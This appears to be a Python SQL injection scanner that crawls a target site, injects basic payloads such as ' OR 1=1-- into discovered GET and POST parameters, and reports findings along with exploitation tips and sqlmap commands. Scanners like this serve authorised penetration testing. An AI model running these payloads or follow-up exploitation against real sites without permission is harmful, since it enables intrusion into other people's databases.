import requests
import time
import urllib.parse
from urllib.parse import urljoin, urlparse
import sys
import re
from bs4 import BeautifulSoup
from collections import defaultdict

class SQLiScanner:
    def __init__(self):
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36'
        })
        # Set default timeout for all requests in this session (optimized for speed)
        self.timeout = 4
        
        # SQL injection payloads for different types of attacks (fast scan limited set)
        self.payloads = {
            'basic': [
                "'",  # Basic quote test
                "' OR '1'='1",  # Always true condition
                "' OR 1=1--",  # Comment-based injection
                "' AND 1=2--",  # False condition test
                "1' OR '1'='1",  # Integer context
            ],
            'time_based': [],
            'union_based': [],
            'error_based': [],
            'boolean_based': []
        }
        
        # Common error messages that indicate SQL injection vulnerabilities
        self.error_patterns = [
            r'SQL syntax.*MySQL',
            r'Warning.*mysql_.*',
            r'valid MySQL result',
            r'MySqlClient\.',
            r'PostgreSQL.*ERROR',
            r'Warning.*pg_.*',
            r'valid PostgreSQL result',
            r'Npgsql\.',
            r'Driver.*SQL.*Server',
            r'OLE DB.*SQL Server',
            r'(\W|\A)SQL Server.*Driver',
            r'Warning.*mssql_.*',
            r'Warning.*odbc_.*',
            r'Warning.*oci_.*',
            r'Warning.*ora_.*',
            r'Oracle error',
            r'Oracle.*Driver',
            r'Warning.*sqlite_.*',
            r'SQLite.*error',
            r'Warning.*firebird.*',
            r'Warning.*maxdb.*',
            r'Warning.*sybase.*',
            r'Sybase message',
            r'Warning.*ingres.*',
            r'Warning.*db2_.*',
            r'CLI Driver.*DB2',
            r'Warning.*informix.*',
            r'com\.informix\.jdbc',
            r'Warning.*access.*',
            r'Microsoft Access Driver',
            r'JET Database Engine',
            r'Access Database Engine',
            r'Warning.*foxpro.*',
            r'Warning.*dbase.*',
        ]
        
        self.vulnerability_count = 0
        self.vulnerable_params = []
        self.scan_note = ''
        self.deep_tested_urls = []
        self.tested_vectors = 0

    def _request_with_fallback(self, method, url, **kwargs):
        """Request wrapper with timeout default and protocol fallback."""
        timeout = kwargs.pop('timeout', self.timeout)
        allow_redirects = kwargs.pop('allow_redirects', True)

        def _send(target_url):
            if method.upper() == 'POST':
                return self.session.post(target_url, timeout=timeout, allow_redirects=allow_redirects, **kwargs)
            return self.session.get(target_url, timeout=timeout, allow_redirects=allow_redirects, **kwargs)

        try:
            return _send(url)
        except requests.exceptions.RequestException as first_error:
            fallback_url = None
            if url.startswith('http://'):
                fallback_url = 'https://' + url[len('http://'):]
            elif url.startswith('https://'):
                fallback_url = 'http://' + url[len('https://'):]

            if not fallback_url:
                raise first_error

            try:
                return _send(fallback_url)
            except requests.exceptions.RequestException:
                raise first_error

    def _extract_form_params(self, url, max_forms=4, max_inputs=8):
        """Extract likely injectable form parameter names from a page."""
        params = set()

        try:
            resp = self._request_with_fallback('GET', url, timeout=6, allow_redirects=True)
            if 'text/html' not in resp.headers.get('content-type', '').lower():
                return params

            soup = BeautifulSoup(resp.text, 'html.parser')
            forms = soup.find_all('form')[:max_forms]

            for form in forms:
                for field in form.find_all(['input', 'textarea', 'select'])[:max_inputs]:
                    name = field.get('name') or field.get('id')
                    if name and re.match(r'^[A-Za-z0-9_\-]{1,50}$', name):
                        params.add(name)
        except Exception:
            return params

        return params

    def _discover_sqli_targets(self, base_url, max_pages=10):
        """Discover same-domain endpoints and known parameters for deep SQLi tests."""
        discovered = []

        try:
            if not base_url.startswith(('http://', 'https://')):
                base_url = 'http://' + base_url

            parsed_base = urlparse(base_url)
            host = parsed_base.netloc

            queue = [base_url]
            visited = set()

            while queue and len(visited) < max_pages:
                current = queue.pop(0)
                if current in visited:
                    continue

                visited.add(current)

                try:
                    resp = self.session.get(current, timeout=5, allow_redirects=True)
                    if 'text/html' not in resp.headers.get('content-type', '').lower():
                        continue

                    parsed = urlparse(current)
                    query_params = set(urllib.parse.parse_qs(parsed.query).keys())
                    form_params = self._extract_form_params(current)
                    params = sorted(query_params.union(form_params))

                    discovered.append({
                        'url': f"{parsed.scheme}://{parsed.netloc}{parsed.path}",
                        'params': params
                    })

                    soup = BeautifulSoup(resp.text, 'html.parser')
                    for a in soup.find_all('a', href=True):
                        href = (a.get('href') or '').strip()
                        if not href or href.startswith('#') or href.lower().startswith('javascript:'):
                            continue

                        absolute = urljoin(current, href)
                        p = urlparse(absolute)
                        if p.netloc != host:
                            continue

                        if re.search(r'\.(jpg|jpeg|png|gif|svg|css|js|ico|pdf|zip|woff2?)$', p.path, re.IGNORECASE):
                            continue

                        if absolute not in visited and absolute not in queue and len(queue) < max_pages:
                            queue.append(absolute)
                except Exception:
                    continue

            # Deduplicate targets by canonical URL and merge params
            merged = defaultdict(set)
            for item in discovered:
                merged[item['url']].update(item['params'])

            result = []
            for target_url, params in merged.items():
                result.append({'url': target_url, 'params': sorted(params)})

            return result

        except Exception as e:
            print(f"[SQLi] Target discovery error: {e}")
            return []

    def _dedupe_vulnerabilities(self, vulnerabilities):
        """Keep highest-confidence finding per (url, param, type)."""
        rank = {'Low': 1, 'Medium': 2, 'High': 3}
        best = {}

        for vuln in vulnerabilities:
            key = (vuln.get('url', ''), vuln.get('param', ''), vuln.get('type', ''))
            current = best.get(key)

            if not current:
                best[key] = vuln
                continue

            current_rank = rank.get(current.get('confidence', 'Low'), 1)
            new_rank = rank.get(vuln.get('confidence', 'Low'), 1)
            if new_rank > current_rank:
                best[key] = vuln

        return list(best.values())

    def _discover_parameterized_links(self, base_url, max_pages=8, max_links=12):
        """Discover same-domain links and prioritize URLs with query parameters for deep SQLi tests."""
        discovered = []

        try:
            if not base_url.startswith(('http://', 'https://')):
                base_url = 'http://' + base_url

            parsed_base = urlparse(base_url)
            host = parsed_base.netloc
            queue = [base_url]
            visited = set()

            while queue and len(visited) < max_pages and len(discovered) < max_links:
                current = queue.pop(0)
                if current in visited:
                    continue
                visited.add(current)

                try:
                    resp = self.session.get(current, timeout=4, allow_redirects=True)
                    if 'text/html' not in resp.headers.get('content-type', '').lower():
                        continue

                    soup = BeautifulSoup(resp.text, 'html.parser')
                    for a in soup.find_all('a', href=True):
                        href = (a.get('href') or '').strip()
                        if not href or href.startswith('#') or href.lower().startswith('javascript:'):
                            continue

                        absolute = urljoin(current, href)
                        p = urlparse(absolute)

                        if p.netloc != host:
                            continue

                        # Ignore static assets
                        if re.search(r'\.(jpg|jpeg|png|gif|svg|css|js|ico|pdf|zip|woff2?)$', p.path, re.IGNORECASE):
                            continue

                        if absolute not in visited and len(queue) < max_pages:
                            queue.append(absolute)

                        if p.query and absolute not in discovered:
                            discovered.append(absolute)
                            if len(discovered) >= max_links:
                                break
                except Exception:
                    continue

            return discovered[:max_links]
        except Exception as e:
            print(f"[SQLi] Deep discovery error: {e}")
            return []
        
    def test_url(self, url, param_name=None, method='GET'):
        """Test a single URL for SQL injection vulnerabilities"""
        print(f"\n[*] Testing URL: {url}")
        print(f"[*] Method: {method}")
        
        if method.upper() == 'GET':
            return self.test_get_sqli(url, param_name)
        elif method.upper() == 'POST':
            return self.test_post_sqli(url, param_name)
    
    def detect_sqli_vulnerability(self, response1, response2, payload, param, url, allow_heuristics=True):
        """Detect SQL injection based on response differences"""
        vulnerability_info = None
        
        # Debug logging
        print(f"    [DEBUG] Baseline: status={response1.status_code}, length={len(response1.text)}")
        print(f"    [DEBUG] Payload response: status={response2.status_code}, length={len(response2.text)}")
        print(f"    [DEBUG] Difference: {len(response2.text) - len(response1.text)} bytes")
        
        # Check for SQL error messages (most reliable) - these are HIGH confidence
        for pattern in self.error_patterns:
            if re.search(pattern, response2.text, re.IGNORECASE):
                print(f"    [DEBUG] ✓ SQL error pattern matched: {pattern}")
                vulnerability_info = {
                    'type': 'Error-based SQL Injection',
                    'param': param,
                    'payload': payload,
                    'url': url,
                    'evidence': f'SQL error pattern detected: {pattern}',
                    'confidence': 'High'
                }
                break
        
        # Check for single quote errors (syntax errors) - must be SQL-specific
        if not vulnerability_info and payload == "'":
            # More specific SQL-related error keywords
            sql_specific_errors = ['syntax.*sql', 'mysql', 'postgresql', 'ora-\d+', 'sqlite', 
                                  'sql server', 'odbc', 'jdbc', 'unterminated.*quote', 'quoted string',
                                  'sql.*error', 'database.*error', 'warning.*mysql', 'pg_query']
            response_lower = response2.text.lower()
            
            # Check for SQL-specific errors
            sql_error_found = any(re.search(pattern, response_lower) for pattern in sql_specific_errors)
            print(f"    [DEBUG] Single quote test: sql_error={sql_error_found}")

            # Require explicit SQL-specific evidence for single quote findings.
            if sql_error_found:
                print(f"    [DEBUG] ✓ Single quote vulnerability detected")
                vulnerability_info = {
                    'type': 'Error-based SQL Injection',
                    'param': param,
                    'payload': payload,
                    'url': url,
                    'evidence': f'SQL syntax error detected with single quote',
                    'confidence': 'High'
                }
        
        # Check for content-based SQLi (page differences)
        if not vulnerability_info and allow_heuristics:
            len_diff = abs(len(response2.text) - len(response1.text))
            
            # Check for boolean-based blind SQLi
            if "OR '1'='1" in payload or "OR 1=1" in payload:
                # True condition should return more content
                if len(response2.text) > len(response1.text) + 30:
                    print(f"    [DEBUG] ✓ Boolean-based SQLi detected (OR true condition)")
                    vulnerability_info = {
                        'type': 'Boolean-based Blind SQL Injection',
                        'param': param,
                        'payload': payload,
                        'url': url,
                        'evidence': f'Always-true condition returned {len_diff} more bytes (baseline: {len(response1.text)}, vuln: {len(response2.text)})',
                        'confidence': 'Medium'
                    }
                else:
                    print(f"    [DEBUG] OR true: difference too small ({len(response2.text) - len(response1.text)} bytes)")
            elif "AND 1=2" in payload or "AND '1'='2" in payload:
                # False condition should return less content  
                if len(response2.text) < len(response1.text) - 30:
                    print(f"    [DEBUG] ✓ Boolean-based SQLi detected (AND false condition)")
                    vulnerability_info = {
                        'type': 'Boolean-based Blind SQL Injection',
                        'param': param,
                        'payload': payload,
                        'url': url,
                        'evidence': f'Always-false condition returned {len_diff} fewer bytes (baseline: {len(response1.text)}, vuln: {len(response2.text)})',
                        'confidence': 'Medium'
                    }
                else:
                    print(f"    [DEBUG] AND false: difference too small ({len(response2.text) - len(response1.text)} bytes)")
            # Check for ORDER BY column enumeration
            elif "ORDER BY" in payload:
                if "ORDER BY 100" in payload:
                    # Should cause error or return different content
                    if response2.status_code == 500 or len_diff > 100:
                        vulnerability_info = {
                            'type': 'Column Enumeration SQL Injection',
                            'param': param,
                            'payload': payload,
                            'url': url,
                            'evidence': f'ORDER BY clause modification caused changes (diff: {len_diff} bytes)',
                            'confidence': 'Medium'
                        }
        
        # Check for time-based SQL injection
        if not vulnerability_info and ('SLEEP' in payload.upper() or 'WAITFOR' in payload.upper() or 'pg_sleep' in payload):
            if response2.elapsed.total_seconds() > 4:  # 5 second delay with some tolerance
                vulnerability_info = {
                    'type': 'Time-based SQL Injection',
                    'param': param,
                    'payload': payload,
                    'url': url,
                    'evidence': f'Response time: {response2.elapsed.total_seconds():.2f}s (expected ~5s delay)',
                    'confidence': 'High'
                }
        
        # Check for union-based injection
        if not vulnerability_info and 'UNION' in payload.upper():
            if abs(len(response2.text) - len(response1.text)) > 150:  # Balanced threshold
                vulnerability_info = {
                    'type': 'Union-based SQL Injection',
                    'param': param,
                    'payload': payload,
                    'url': url,
                    'evidence': f'Response length difference: {len(response2.text) - len(response1.text)} bytes',
                    'confidence': 'Medium'
                }
        
        return vulnerability_info
    
    def test_get_sqli(self, url, param_name=None):
        """Test GET parameters for SQL injection"""
        vulnerable_payloads = []
        self.scan_note = ''
        
        # Parse URL to extract existing parameters
        from urllib.parse import urlparse, parse_qs
        parsed_url = urlparse(url)
        existing_params = parse_qs(parsed_url.query)
        
        # Skip major sites that are unlikely to be vulnerable
        domain = parsed_url.netloc.lower()
        major_sites = ['google.com', 'facebook.com', 'youtube.com', 'twitter.com', 'instagram.com', 
                      'amazon.com', 'microsoft.com', 'apple.com', 'linkedin.com', 'reddit.com']
        if any(site in domain for site in major_sites):
            print(f"[*] Skipping {domain} - major website unlikely to have SQLi vulnerabilities")
            return []
        
        # If no parameters in URL and no specific parameter is provided,
        # avoid synthetic parameter fuzzing that creates false positives.
        if not existing_params and not param_name:
            print("[*] No URL parameters found. Skipping synthetic parameter fuzzing to avoid false positives.")
            self.scan_note = (
                "No URL parameters found on this page. SQLi checks are limited to discovered parameterized links."
            )
            return []
        
        # Get baseline response (try multiple times for consistency)
        try:
            print("[*] Getting baseline response...")
            baseline_response = self._request_with_fallback('GET', url, timeout=4, allow_redirects=True)
            print(f"[*] Baseline response: {baseline_response.status_code}, Length: {len(baseline_response.text)} bytes")
        except requests.exceptions.RequestException as e:
            print(f"[!] Error getting baseline response: {e}")
            self.scan_note = f"Target unreachable for SQLi baseline request: {e}"
            return []
        
        # If URL has parameters, test those first (limit to 3 params max)
        if existing_params and not param_name:
            test_params = list(existing_params.keys())[:3]
            print(f"[*] Found parameters in URL: {', '.join(test_params)}")
        # If no specific parameter provided, try common parameter names (limit to 3)
        elif not param_name:
            test_params = ['id', 'user', 'search']
            print("[*] No parameter specified. Testing common parameter names...")
        else:
            test_params = [param_name]
        
        for param in test_params:
            print(f"\n[*] Testing parameter: {param}")

            param_exists_in_url = bool(existing_params and param in existing_params)

            # Use a parameter-specific control response when fuzzing added parameters
            # so payload comparisons are not made against a fundamentally different page state.
            param_baseline = baseline_response
            if not param_exists_in_url:
                try:
                    control_value = 'sqli_control_value'
                    param_baseline = self._request_with_fallback(
                        'GET',
                        url,
                        params={param: control_value},
                        timeout=4,
                        allow_redirects=True
                    )
                    print(f"[*] Control baseline for '{param}': {param_baseline.status_code}, Length: {len(param_baseline.text)} bytes")
                except requests.exceptions.RequestException:
                    param_baseline = baseline_response
            
            # Only test basic payloads category
            category = 'basic'
            payloads = self.payloads[category]
            print(f"\n[*] Testing {len(payloads)} basic SQL injection payloads...")
            
            for i, payload in enumerate(payloads, 1):
                try:
                    print(f"[*] Testing payload {i}/{len(payloads)}: {payload[:50]}...")
                    
                    # Build URL with modified parameter
                    if existing_params and param in existing_params:
                        # Replace existing parameter value with payload
                        test_params_dict = {k: v[0] if isinstance(v, list) else v for k, v in existing_params.items()}
                        test_params_dict[param] = payload
                        response = self._request_with_fallback(
                            'GET',
                            parsed_url.scheme + '://' + parsed_url.netloc + parsed_url.path,
                            params=test_params_dict,
                            timeout=4,
                            allow_redirects=True
                        )
                    else:
                        # Add new parameter
                        response = self._request_with_fallback(
                            'GET',
                            url,
                            params={param: payload},
                            timeout=4,
                            allow_redirects=True
                        )
                    
                    print(f"    Response: {response.status_code}, Length: {len(response.text)} bytes")
                    
                    # Detect vulnerability
                    vuln_info = self.detect_sqli_vulnerability(
                        param_baseline,
                        response,
                        payload,
                        param,
                        url,
                        allow_heuristics=param_exists_in_url
                    )
                    
                    if vuln_info:
                        if not param_exists_in_url and vuln_info.get('confidence') != 'High':
                            print("    [DEBUG] Skipping low-confidence finding for synthetic parameter")
                            continue

                        print(f"[!] {vuln_info['type']} VULNERABILITY FOUND!")
                        print(f"    Parameter: {param}")
                        print(f"    Payload: {payload}")
                        print(f"    Evidence: {vuln_info['evidence']}")
                        print(f"    Response Status: {response.status_code}")
                        
                        vuln_info['method'] = 'GET'
                        vuln_info['category'] = category
                        vulnerable_payloads.append(vuln_info)
                        
                        self.vulnerability_count += 1
                        if param not in self.vulnerable_params:
                            self.vulnerable_params.append(param)

                        # Report one strong finding per parameter to reduce noise.
                        break

                    self.tested_vectors += 1
                    
                    # Small delay to be respectful
                    time.sleep(0.1)
                    
                except requests.exceptions.RequestException as e:
                    print(f"[!] Error testing payload: {e}")
                    continue
        
        return vulnerable_payloads
    
    def test_post_sqli(self, url, param_name=None):
        """Test POST parameters for SQL injection"""
        vulnerable_payloads = []
        
        # Get baseline response
        try:
            print("[*] Getting baseline POST response...")
            baseline_response = self._request_with_fallback('POST', url, data={}, timeout=5)
        except requests.exceptions.RequestException as e:
            print(f"[!] Error getting baseline response: {e}")
            self.scan_note = f"Target unreachable for SQLi baseline request: {e}"
            return []
        
        if not param_name:
            # Limit to 3 most common POST parameters for faster scanning
            test_params = ['id', 'user', 'search']
        else:
            test_params = [param_name]
        
        for param in test_params:
            print(f"\n[*] Testing POST parameter: {param}")
            
            # Only test basic payloads category
            category = 'basic'
            payloads = self.payloads[category]
            print(f"\n[*] Testing {len(payloads)} basic SQL injection payloads...")
            
            for i, payload in enumerate(payloads, 1):
                try:
                    print(f"[*] Testing payload {i}/{len(payloads)}: {payload[:50]}...")
                    
                    # Send POST request with payload
                    response = self._request_with_fallback('POST', url, data={param: payload}, timeout=5)
                    
                    # Detect vulnerability
                    vuln_info = self.detect_sqli_vulnerability(
                        baseline_response,
                        response,
                        payload,
                        param,
                        url,
                        allow_heuristics=False
                    )
                    
                    if vuln_info:
                        print(f"[!] {vuln_info['type']} VULNERABILITY FOUND!")
                        print(f"    Parameter: {param}")
                        print(f"    Payload: {payload}")
                        print(f"    Evidence: {vuln_info['evidence']}")
                        print(f"    Response Status: {response.status_code}")
                        
                        vuln_info['method'] = 'POST'
                        vuln_info['category'] = category
                        vulnerable_payloads.append(vuln_info)
                        
                        self.vulnerability_count += 1
                        if param not in self.vulnerable_params:
                            self.vulnerable_params.append(param)

                        # Report one strong finding per parameter to reduce noise.
                        break

                    self.tested_vectors += 1
                    
                    time.sleep(0.1)
                    
                except requests.exceptions.RequestException as e:
                    print(f"[!] Error testing payload: {e}")
                    continue
        
        return vulnerable_payloads
    
    def scan_for_api(self, url, param_name=None, method='GET'):
        """Simplified scan method for API usage"""
        self.vulnerability_count = 0
        self.vulnerable_params = []
        self.scan_note = ''
        self.deep_tested_urls = []
        self.tested_vectors = 0
        
        vulnerabilities = self.test_url(url, param_name, method)

        # Automatic deep SQLi test when GET mode and no explicit parameter (fast mode: limited depth)
        if method.upper() == 'GET' and not param_name:
            discovered_targets = self._discover_sqli_targets(url, max_pages=3)  # Fast: only 3 pages
            self.deep_tested_urls = [item['url'] for item in discovered_targets]

            for target in discovered_targets:
                # Early exit if vulnerability already found
                if vulnerabilities:
                    break
                    
                target_url = target['url']
                params = target.get('params', [])

                # If no discovered params, skip synthetic fuzzing for that page.
                if not params:
                    continue

                for discovered_param in params[:2]:  # Fast: only 2 params per page
                    try:
                        deep_vulns = self.test_get_sqli(target_url, param_name=discovered_param)
                        if deep_vulns:
                            vulnerabilities.extend(deep_vulns)
                            break  # Early exit on first vuln
                    except Exception:
                        continue

            if discovered_targets:
                deep_note = f"Deep-tested {len(discovered_targets)} discovered same-domain pages with real query/form parameters."
                if self.scan_note:
                    self.scan_note = f"{self.scan_note} {deep_note}"
                else:
                    self.scan_note = deep_note

        if self.tested_vectors > 0 and len(vulnerabilities) == 0:
            self.scan_note = (
                f"No SQL injection vulnerability detected after automatic deep testing "
                f"({self.tested_vectors} payload tests executed)."
            )
        
        vulnerabilities = self._dedupe_vulnerabilities(vulnerabilities)

        # Create summary report
        report = {
            'total_vulnerabilities': len(vulnerabilities),
            'vulnerable_params': self.vulnerable_params,
            'vulnerabilities': vulnerabilities,
            'vulnerability_types': {},
            'scan_note': self.scan_note,
            'limited_scan': bool(self.scan_note and len(vulnerabilities) == 0 and self.tested_vectors == 0),
            'deep_tested_pages': len(self.deep_tested_urls)
        }
        
        # Group by type
        for vuln in vulnerabilities:
            vuln_type = vuln['type']
            if vuln_type not in report['vulnerability_types']:
                report['vulnerability_types'][vuln_type] = 0
            report['vulnerability_types'][vuln_type] += 1
        
        return report
    
    def generate_report(self, results):
        """Generate a detailed vulnerability report"""
        print("\n" + "="*60)
        print("            SQL INJECTION VULNERABILITY REPORT")
        print("="*60)
        
        if not results:
            print("[✓] NO SQL INJECTION VULNERABILITIES FOUND")
            print("    The target appears to be secure against basic SQL injection attacks.")
            return
        
        print(f"[!] TOTAL VULNERABILITIES FOUND: {len(results)}")
        print(f"[!] VULNERABLE PARAMETERS: {len(self.vulnerable_params)}")
        print(f"[!] VULNERABLE PARAMS: {', '.join(self.vulnerable_params)}")
        
        # Group by vulnerability type
        vuln_types = {}
        for vuln in results:
            vuln_type = vuln['type']
            if vuln_type not in vuln_types:
                vuln_types[vuln_type] = []
            vuln_types[vuln_type].append(vuln)
        
        print(f"\n[!] VULNERABILITY TYPES FOUND:")
        for vuln_type, vulns in vuln_types.items():
            print(f"    - {vuln_type}: {len(vulns)} instances")
        
        print("\n[!] DETAILED FINDINGS:")
        for i, vuln in enumerate(results, 1):
            print(f"\n--- Vulnerability #{i} ---")
            print(f"Type: {vuln['type']}")
            print(f"URL: {vuln['url']}")
            print(f"Method: {vuln['method']}")
            print(f"Parameter: {vuln['param']}")
            print(f"Payload: {vuln['payload']}")
            print(f"Evidence: {vuln['evidence']}")
            print(f"Category: {vuln['category']}")
            
        print("\n[!] EXPLOITATION TIPS:")
        print("1. Use tools like sqlmap for automated exploitation")
        print("2. Manually test payloads in browser/Burp Suite")
        print("3. Try different encoding methods (URL, hex, etc.)")
        print("4. Test for database-specific functions and syntax")
        print("5. Look for information disclosure in error messages")
        
        print("\n[!] ADVANCED TESTING:")
        print("1. Test with different SQL comment styles (-- vs #)")
        print("2. Try stacked queries (; commands)")
        print("3. Test for second-order SQL injection")
        print("4. Check for blind SQL injection techniques")
        
        print("\n[!] REMEDIATION:")
        print("1. Use parameterized queries/prepared statements")
        print("2. Implement proper input validation and sanitization")
        print("3. Use stored procedures with parameterized inputs")
        print("4. Apply principle of least privilege to database accounts")
        print("5. Enable SQL query logging and monitoring")
        print("6. Use Web Application Firewall (WAF) rules")
        print("7. Regular security code reviews and testing")

def main():
    scanner = SQLiScanner()
    
    print("="*60)
    print("        AUTOMATED SQL INJECTION VULNERABILITY SCANNER")
    print("="*60)
    print("WARNING: This tool is for educational purposes only!")
    print("Only test on websites you own or have permission to test.")
    print("="*60)
    
    # Get user input
    target_url = input("\n[*] Enter target URL: ").strip()
    
    if not target_url:
        print("[!] No URL provided. Using default test URL...")
        target_url = "http://testphp.vulnweb.com/artists.php"
    
    # Validate URL
    try:
        parsed = urlparse(target_url)
        if not parsed.scheme:
            target_url = "http://" + target_url
    except:
        print("[!] Invalid URL format")
        return
    
    param_name = input("[*] Enter parameter name (leave empty for auto-detection): ").strip()
    if not param_name:
        param_name = None
    
    method = input("[*] Enter HTTP method (GET/POST) [default: GET]: ").strip().upper()
    if method not in ['GET', 'POST']:
        method = 'GET'
    
    print(f"\n[*] Starting SQL injection scan...")
    print(f"[*] Target: {target_url}")
    print(f"[*] Parameter: {param_name or 'Auto-detect'}")
    print(f"[*] Method: {method}")
    
    total_payloads = sum(len(payloads) for payloads in scanner.payloads.values())
    print(f"[*] Total payloads to test: {total_payloads}")
    print(f"[*] Payload categories: {', '.join(scanner.payloads.keys())}")
    
    # Run the scan
    all_vulnerabilities = []
    
    try:
        vulnerabilities = scanner.test_url(target_url, param_name, method)
        all_vulnerabilities.extend(vulnerabilities)
        
        # Generate report
        scanner.generate_report(all_vulnerabilities)
        
        # Additional suggestions
        if all_vulnerabilities:
            print(f"\n[!] NEXT STEPS:")
            print(f"[*] Consider using sqlmap for advanced exploitation:")
            print(f"    sqlmap -u \"{target_url}\" --batch --risk=3 --level=5")
            if param_name:
                print(f"    sqlmap -u \"{target_url}\" -p \"{param_name}\" --batch")
        
    except KeyboardInterrupt:
        print("\n[!] Scan interrupted by user")
    except Exception as e:
        print(f"\n[!] Error during scan: {e}")

if __name__ == "__main__":
    main()
